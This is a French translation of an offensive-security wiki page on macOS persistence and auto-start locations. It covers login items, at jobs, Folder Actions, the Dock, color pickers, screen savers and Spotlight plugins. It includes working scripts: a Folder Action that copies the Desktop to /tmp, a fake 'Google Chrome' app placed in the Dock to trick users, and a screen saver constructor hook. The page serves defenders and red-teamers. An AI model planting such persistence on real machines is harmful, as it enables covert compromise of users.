Dans **Réglages Système → Général → Ouverture et extensions**, les utilisateurs peuvent consulter les éléments d’ouverture de session et d’arrière-plan. macOS 13 et les versions ultérieures fournissent [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) pour enregistrer les éléments d’ouverture de session, les agents de lancement et les démons de lancement intégrés à une application. Son [comportement de `register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) varie selon le type et l’état d’approbation. **Placer une application auxiliaire dans un bundle d’app ne suffit pas à enregistrer un nouvel élément d’ouverture de session.** À l’inverse, si l’exécutable d’une application auxiliaire déjà enregistrée est modifiable, sa modification peut affecter son prochain lancement sans nouvel enregistrement ; vérifiez d’abord le chemin réel et les contrôles de signature du code.

Voici une méthode en lecture seule pour rechercher des applications auxiliaires intégrées sur un Mac ; elle ne les enregistre ni ne les lance :

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

Pour un fichier plist de lancement intégré, résolvez `BundleProgram` **par rapport à la racine du bundle de l’application** (par exemple `Contents/MacOS/Helper`), comme le précise [le guide de migration de la gestion des services d’Apple](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos). Un inventaire en lecture seule de `/Applications` sur le Mac de recherche a trouvé 14 entrées d’applications auxiliaires intégrées et cinq déclarations `BundleProgram` ; les cinq cibles ont été résolues, et deux ont passé un contrôle de possibilité d’écriture par l’utilisateur. Ce contrôle ne **permet pas** d’établir que l’une ou l’autre des applications auxiliaires est enregistrée, activée, exécutable après validation de la signature ou accessible depuis un bac à sable. `sfltool dumpbtm` a répertorié 150 enregistrements nommés sur ce Mac ; c’est un outil d’inspection, et non un test indiquant que chaque enregistrement est actif.

Les anciens éléments d’ouverture de session peuvent également être gérés au moyen des événements Apple. Il est possible de les répertorier, de les ajouter et de les supprimer depuis la ligne de commande, bien que leur ajout modifie la configuration persistante d’ouverture de session de l’utilisateur et puisse nécessiter une approbation pour Automatisation :<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` est un détail d’implémentation, et non un emplacement pris en charge où installer une charge utile en écrivant simplement un fichier. L’ancienne API `SMLoginItemSetEnabled` est remplacée pour les nouvelles applications auxiliaires par `SMAppService` ; le chemin `/var/db/com.apple.xpc.launchd/loginitems.501.plist` mentionné précédemment dans la page était absent de la machine de test sous macOS 26.5.2. Pour évaluer les éléments d’ouverture de session modernes, utilisez l’API d’enregistrement et l’état affiché par l’interface système, plutôt qu’un chemin de base de données présumé.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP comme élément d’ouverture de session

(Consultez la section précédente sur les éléments d’ouverture de session ; ceci est un complément)

Si vous stockez un fichier **ZIP** en tant qu’**élément d’ouverture** , l’**`Archive Utility`** l’ouvrira et, si le fichier ZIP était par exemple stocké dans **`~/Library`** et contenait le dossier **`LaunchAgents/file.plist`** avec une porte dérobée, ce dossier sera créé (il n’existe pas par défaut) et le fichier plist sera ajouté. Ainsi, à la prochaine ouverture de session de l’utilisateur, la **porte dérobée indiquée dans le fichier plist sera exécutée**.

Une autre option consisterait à créer les fichiers **`.bash_profile`** et **`.zshenv`** dans le répertoire HOME de l’utilisateur. Ainsi, même si le dossier LaunchAgents existe déjà, cette technique fonctionnerait toujours.

### At

Article détaillé : [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez **exécuter** **`at`** , et celui-ci doit être **activé**
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Emplacement

- Vous devez **exécuter** **`at`** , et celui-ci doit être **activé**

#### **Description**

Les tâches `at` sont conçues pour **planifier des tâches ponctuelles** à exécuter à des heures précises. Contrairement aux tâches cron, les tâches `at` sont automatiquement supprimées après leur exécution. Il est important de noter que ces tâches persistent après les redémarrages du système, ce qui peut en faire des risques pour la sécurité dans certaines conditions.<sup>[[16]](#references)</sup>

Le fichier `com.apple.atrun.plist` fourni contient la valeur `Disabled = true`, mais launchd conserve séparément les dérogations effectives d’activation et de désactivation. Sur la machine de test macOS 26.5.2, `launchctl print-disabled system` indiquait que `com.apple.atrun` était **activé** , malgré cette clé présente dans le fichier fourni. Vérifiez l’état effectif avant d’affirmer que les tâches `at` seront exécutées :

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Un administrateur peut activer un service `atrun` désactivé à l’aide de `launchctl` ; l’exemple historique suivant modifie l’état d’un service système et n’a **pas** été exécuté sur le Mac de recherche :

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Cela créera un fichier dans une heure :

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Vérifiez la file d’attente des tâches à l’aide de `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

On peut voir ci-dessus deux tâches planifiées. Nous pouvons afficher les détails d’une tâche à l’aide de `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Si les tâches AT ne sont pas activées, les tâches créées ne seront pas exécutées.

Les **fichiers de tâches** se trouvent dans `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

Le nom de fichier contient la file d’attente, le numéro de la tâche et l’heure à laquelle son exécution est prévue. Prenons par exemple `a0001a019bdcd2`.

- `a` - il s’agit de la file d’attente
- `0001a` - numéro du travail en hexadécimal, `0x1a = 26`
- `019bdcd2` - heure en hexadécimal. Elle représente le nombre de minutes écoulées depuis l’époque Unix. `0x019bdcd2` correspond à `26991826` en décimal. En le multipliant par 60, on obtient `1619509560`, soit `GMT: 2021. April 27., Tuesday 7:46:00`.

Si nous affichons le fichier de travail, nous constatons qu’il contient les mêmes informations que celles obtenues avec `at -c`.

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Alertes d’ouverture de fichier du Calendrier

- **Cible d’écriture :** Un bundle d’app exécutables ou un autre fichier **déjà sélectionné** par une alerte personnalisée **Ouvrir le fichier** d’un événement du Calendrier. La création ou la modification de l’alerte elle-même nécessite l’accès à cet événement du calendrier via Calendrier ou une source de données de calendrier autorisée ; l’écriture d’un fichier quelconque ne crée pas d’alerte.
- **Déclencheur :** L’heure prévue de l’alerte sur un Mac où Calendrier traite l’événement. Un événement récurrent peut répéter l’action. [Le guide actuel d’Apple sur Calendrier](https://support.apple.com/guide/calendar/icl1012/mac) confirme la disponibilité de l’option d’alerte **Personnalisée → Ouvrir le fichier** dans macOS 26.
- **Identité d’exécution et contrôles :** Calendrier ouvre le fichier choisi pour l’utilisateur connecté, au moyen de l’application qui lui est associée. Le lancement d’un bundle d’app peut exécuter son code en tant que cet utilisateur, sous réserve de Gatekeeper, de la mise en quarantaine et des autres vérifications de macOS. Un simple fichier de script peut uniquement s’ouvrir dans un éditeur ; son extension ne prouve pas à elle seule que du code est exécuté.

Pour évaluer un élément potentiel en toute sécurité, examinez l’alerte de l’événement dans Calendrier et les permissions du fichier sélectionné. Cette méthode a été documentée à partir du guide d’Apple et n’a **pas** été exécutée sur le Mac de recherche, car la tester aurait modifié un calendrier actif et nécessité d’attendre un événement sur le bureau. Dans un compte jetable, un test peut sélectionner un bundle d’app ne contenant qu’un marqueur, définir une alerte Ouvrir le fichier pour un moment proche, confirmer le lancement, puis supprimer l’événement et l’app.

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Automatisations Raccourcis sur macOS

- **Cible d’écriture :** Un fichier exécutable **déjà référencé** par une action d’un raccourci, ou un raccourci existant qu’un utilisateur autorisé peut modifier. Un fichier `.shortcut` quelconque ou une écriture dans une base de données Raccourcis non documentée ne constitue pas une méthode prise en charge pour enregistrer une automatisation.
- **Déclencheur et identité :** Un événement d’automatisation préalablement configuré et activé, comme une heure de la journée ou un événement lié à une app, lance le raccourci pour l’utilisateur connecté. [Le guide actuel d’Apple sur les automatisations Mac](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) répertorie les événements pris en charge, explique dans quels cas une automatisation peut s’exécuter sans demander de confirmation et décrit comment supprimer un déclencheur. [Le guide d’Apple sur la confidentialité de Raccourcis](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) exige l’autorisation **Autoriser l’exécution des scripts** pour les actions de script, et les actions individuelles peuvent toujours demander des autorisations.

Il s’agit d’un chemin conditionnel de l’écriture à l’exécution, **uniquement lorsque l’action existante charge une cible modifiable**. La création d’une nouvelle automatisation via l’interface utilisateur modifie les réglages actifs ; cette opération n’a pas été tentée sur le Mac de recherche. Dans un compte jetable, un propriétaire peut configurer un raccourci déclenché à une heure précise, dont le script crée `/tmp/ht-shortcuts-marker`, activer les autorisations nécessaires, vérifier la présence du marqueur après le déclenchement, puis supprimer l’automatisation, le raccourci et le marqueur.

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Actions Automator et Actions rapides

- **Cibles d’écriture :** `~/Library/Automator/*.action` (utilisateur) et `/Library/Automator/*.action` (administrateur) pour les bundles d’action. Un flux de travail Action rapide enregistré se trouve généralement dans `~/Library/Services/*.workflow` ; vérifiez le chemin réel du flux de travail sélectionné par l’utilisateur. [La référence d’Apple sur le framework Automator](https://developer.apple.com/documentation/automator) répertorie les répertoires de recherche des actions.
- **Déclenchement :** Automator charge les bundles d’actions disponibles lorsqu’il est lancé, mais la tâche d’une action s’exécute lorsqu’un workflow qui l’utilise est exécuté. Une action rapide s’exécute lorsque l’utilisateur la sélectionne dans le Finder, les Services ou un autre menu exposé. Un workflow d’action de dossier s’exécute lorsque des éléments sont ajoutés au dossier **déjà associé** , et un workflow d’alarme de calendrier s’exécute à l’heure de son événement. [Les types de workflows d’Apple](https://support.apple.com/guide/automator/aut7cac58839/mac) distinguent ces événements. Le simple fait d’écrire une action ou un workflow n’associe pas de dossier et ne programme pas d’événement de calendrier.
- **Identité d’exécution et contrôles :** le compte qui exécute le workflow ; Automator ou l’app à l’origine de l’appel doit charger l’action, et les contrôles actuels de signature du code ou de confidentialité doivent l’autoriser. Un bundle d’action accessible en écriture déjà référencé par un workflow actif constitue un cas différent de l’installation d’une nouvelle action suivie de l’attente de sa sélection.

Les répertoires utilisateur `Automator` et `Services` étaient présents sur le Mac de test sous macOS 26.5.2 ; `/Library/Automator` était absent. Aucun workflow actif n’a été créé, associé ou exécuté. Utilisez un compte jetable et une action/un workflow qui ne fait qu’écrire un marqueur pour confirmer un chemin de chargement particulier. La section distincte sur les [actions de dossier](#folder-actions) décrit plus en détail cette source d’événements.

### <span class="translation-source-anchor" id="folder-actions"></span>Actions de dossier

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Compte rendu : [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez pouvoir appeler `osascript` avec des arguments pour contacter **`System Events`** afin de pouvoir configurer les actions de dossier
- Contournement de TCC : [🟠](https://emojipedia.org/large-orange-circle)
  - Il dispose de certaines autorisations TCC de base, comme celles pour le Bureau, Documents et Téléchargements

#### <span class="translation-source-anchor" id="location-14"></span>Emplacement

- **`/Library/Scripts/Folder Action Scripts`**
  - Racine requise
  - **Déclenchement** : accès au dossier spécifié
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Déclenchement** : accès au dossier spécifié

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Description et exploitation

Les actions de dossier sont des scripts déclenchés automatiquement par les changements dans un dossier, comme l’ajout ou la suppression d’éléments, ou d’autres actions comme l’ouverture ou le redimensionnement de la fenêtre du dossier. Ces actions peuvent être utilisées pour diverses tâches et déclenchées de différentes façons, par exemple à l’aide de l’interface du Finder ou de commandes de terminal.<sup>[[17]](#references)[[18]](#references)</sup>

Pour configurer les actions de dossier, plusieurs options s’offrent à vous :

1. Créer un flux de travail d’action de dossier avec [Automator](https://support.apple.com/guide/automator/welcome/mac) et l’installer comme service.
2. Associer manuellement un script via la configuration des actions de dossier dans le menu contextuel d’un dossier.
3. Utiliser OSAScript pour envoyer des messages Apple Event à `System Events.app` afin de configurer une action de dossier par programmation.
   - Cette méthode est particulièrement utile pour intégrer l’action au système et lui conférer une certaine persistance.

Le script suivant est un exemple de ce qui peut être exécuté par une action de dossier :

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Pour rendre le script ci-dessus utilisable par les actions de dossier, compilez-le avec :

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Une fois le script compilé, configurez les actions de dossier en exécutant le script ci-dessous. Ce script activera les actions de dossier à l’échelle du système et associera spécifiquement le script compilé précédemment au dossier Bureau.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Exécutez le script de configuration avec :

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Voici comment mettre en œuvre cette persistance via l’interface graphique :

Voici le script qui sera exécuté :

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Compilez-le avec : `osacompile -l JavaScript -o folder.scpt source.js`

Déplacez-le vers :

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Ensuite, ouvrez l’app `Folder Actions Setup`, sélectionnez le **dossier à surveiller** , puis sélectionnez, dans votre cas, **`folder.scpt`** (dans mon cas, je l’ai appelé output2.scp) :

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Maintenant, si vous ouvrez ce dossier avec **Finder**, votre script sera exécuté.

Cette configuration était stockée au format base64 dans le **fichier plist** situé dans **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** .

Essayons maintenant de préparer cette persistance sans accès à l’interface graphique :

1. **Copiez `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** dans `/tmp` pour en faire une sauvegarde :
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Supprimez** les actions de dossier que vous venez de configurer :

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Maintenant que l’environnement est vide

3. Copiez le fichier de sauvegarde : `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Ouvrez l’app Folder Actions Setup.app pour charger cette configuration : `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> Et ça n’a pas fonctionné pour moi, mais voici les instructions de l’article :(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Raccourcis du Dock

Article : [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez avoir installé une application malveillante dans le système
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Emplacement

- `~/Library/Preferences/com.apple.dock.plist`
  - **Déclencheur** : lorsque l’utilisateur clique sur l’app dans le Dock

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Description et exploitation

Toutes les applications qui apparaissent dans le Dock sont définies dans le fichier plist : **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Il est possible d’**ajouter une application** simplement avec :

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

En recourant à de l’**ingénierie sociale** , vous pourriez **vous faire passer, par exemple, pour Google Chrome** dans le Dock et exécuter en réalité votre propre script :

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Méthodes de saisie

- **Cible d’écriture :** un bundle d’application de méthode de saisie contenant du code, installé dans `~/Library/Input Methods/` (utilisateur) ou `/Library/Input Methods/` (administrateur). Il s’agit d’un cas différent des fichiers de mappage de clavier en texte brut `.inputplugin` d’Apple, qui ne constituent pas à eux seuls une charge utile de code arbitraire.
- **Déclencheur :** l’utilisateur ajoute/active la source de saisie dans **Réglages Système → Clavier → Saisie de texte** , puis la sélectionne ou l’utilise. Le simple fait de copier un bundle dans le répertoire ne prouve pas que macOS le lancera. Le [guide actuel d’Apple sur les sources de saisie](https://support.apple.com/guide/mac-help/mchl84525d76/mac) décrit l’activation et le changement de source ; la [documentation d’Apple sur InputMethodKit](https://developer.apple.com/documentation/inputmethodkit) traite des méthodes de saisie contenant du code.
- **Identité d’exécution et contrôles :** la méthode s’exécute pour l’utilisateur connecté, sous réserve de l’enregistrement de la méthode de saisie, de la signature du code et des contrôles de sécurité en vigueur de macOS. Les méthodes déjà activées dont l’exécutable est accessible en écriture nécessitent une analyse distincte du chemin d’exécution et de la signature.

L’[ancienne note d’Apple sur les méthodes de saisie tierces](https://developer.apple.com/library/archive/qa/qa1810/_index.html) avertissait déjà que la copie de certaines méthodes de palette dans ces répertoires ne les fait même pas apparaître dans Sources de saisie. Sur le Mac de recherche sous macOS 26.5.2, le répertoire de l’utilisateur existe, mais aucun bundle n’a été installé ni activé ; il s’agit donc d’un chemin conditionnel documenté et non d’un résultat d’exécution locale.

### <span class="translation-source-anchor" id="color-pickers"></span>Sélecteurs de couleurs

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Une action très précise doit être effectuée
  - Vous aboutirez dans un autre bac à sable
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Emplacement

- `/Library/ColorPickers`
  - Droits root requis
  - Déclencheur : utiliser le sélecteur de couleurs
- `~/Library/ColorPickers`
  - Déclencheur : utiliser le sélecteur de couleurs

#### <span class="translation-source-anchor" id="description--exploit"></span>Description et exploitation

**Compilez un bundle de sélecteur de couleurs** avec votre code (vous pouvez utiliser [**celui-ci, par exemple**](https://github.com/viktorstrate/color-picker-plus)) et ajoutez un constructeur (comme dans la section [Économiseur d’écran](macos-auto-start-locations.md#screen-saver)) et copiez le bundle dans `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Ensuite, lorsque le sélecteur de couleurs est déclenché, votre bundle devrait également s’exécuter.

Cela suppose qu’une application compatible ouvre le panneau de couleurs du système et sélectionne le sélecteur installé. [Le guide d’Apple sur le panneau de couleurs](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) décrit les emplacements historiques des bundles. Une vérification du chemin local a trouvé le service XPC historique du sélecteur de couleurs, mais aucun sélecteur n’était installé ou chargé sur le Mac de recherche ; ne déduisez pas un contournement de TCC de ce seul chemin.

Notez que le binaire qui charge votre bibliothèque est soumis à un **bac à sable très restrictif** : `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Modules Finder Sync

**Compte rendu** : [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Compte rendu** : [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Utile pour contourner le bac à sable : **Non, car vous devez exécuter votre propre application**
- Contournement de TCC : dépend du bac à sable et des autorisations de l’extension activée ; aucun contournement général n’a été établi.

#### <span class="translation-source-anchor" id="location-17"></span>Emplacement

- Une application spécifique

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Description et exploitation

Un exemple d’application avec une extension Finder Sync [**est disponible ici**](https://github.com/D00MFist/InSync).

Les applications peuvent avoir des `Finder Sync Extensions`. Cette extension se trouve dans une application qui sera exécutée. De plus, pour que l’extension puisse exécuter son code, elle **doit être signée** avec un certificat de développeur Apple valide, elle doit être **placée dans un bac à sable** (bien que des exceptions moins strictes puissent être ajoutées) et elle doit être enregistrée avec quelque chose comme :<sup>[[21]](#references)[[22]](#references)</sup>

Une extension installée doit également être **activée** et invoquée pour un emplacement ou un élément Finder pertinent ; écrire un bundle `.appex` arbitraire ne suffit pas. [L’API Finder Sync d’Apple](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) expose l’état d’activation. Les commandes `pluginkit` ci-dessous illustrent l’inscription et l’activation explicites, et non un démarrage automatique à partir d’un simple fichier. Cette méthode a été examinée dans la documentation ; aucune nouvelle extension n’a été installée ni activée sur le Mac de recherche.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Économiseur d’écran

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Compte rendu : [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous aboutirez dans un bac à sable d’application standard
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>Emplacement

- `/System/Library/Screen Savers`
  - Droits root requis
  - **Déclencheur** : sélectionner l’économiseur d’écran
- `/Library/Screen Savers`
  - Droits root requis
  - **Déclencheur** : sélectionner l’économiseur d’écran
- `~/Library/Screen Savers`
  - **Déclencheur** : sélectionner l’économiseur d’écran

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>Description et exploitation

Créez un nouveau projet dans Xcode et sélectionnez le modèle permettant de générer un nouvel **économiseur d’écran**. Ensuite, ajoutez-y votre code, par exemple le code suivant pour générer des journaux.<sup>[[23]](#references)[[24]](#references)</sup>

**Compilez** -le, puis copiez le bundle `.saver` dans **`~/Library/Screen Savers`**. Ensuite, ouvrez l’interface graphique Économiseur d’écran et cliquez simplement dessus : il devrait générer de nombreux journaux :

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Notez que, dans les droits d’accès du binaire qui charge ce code (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`), vous trouverez **`com.apple.security.app-sandbox`** ; vous serez donc **dans le bac à sable d’application standard**.

Code de l’économiseur d’écran :

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>Modules Spotlight

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Utile pour contourner le bac à sable : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous aboutirez dans un bac à sable d’application
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - Le bac à sable semble très limité

#### <span class="translation-source-anchor" id="location-19"></span>Emplacement

- `~/Library/Spotlight/`
  - **Déclencheur** : un nouveau fichier doté d’une extension gérée par le plug-in Spotlight est créé.
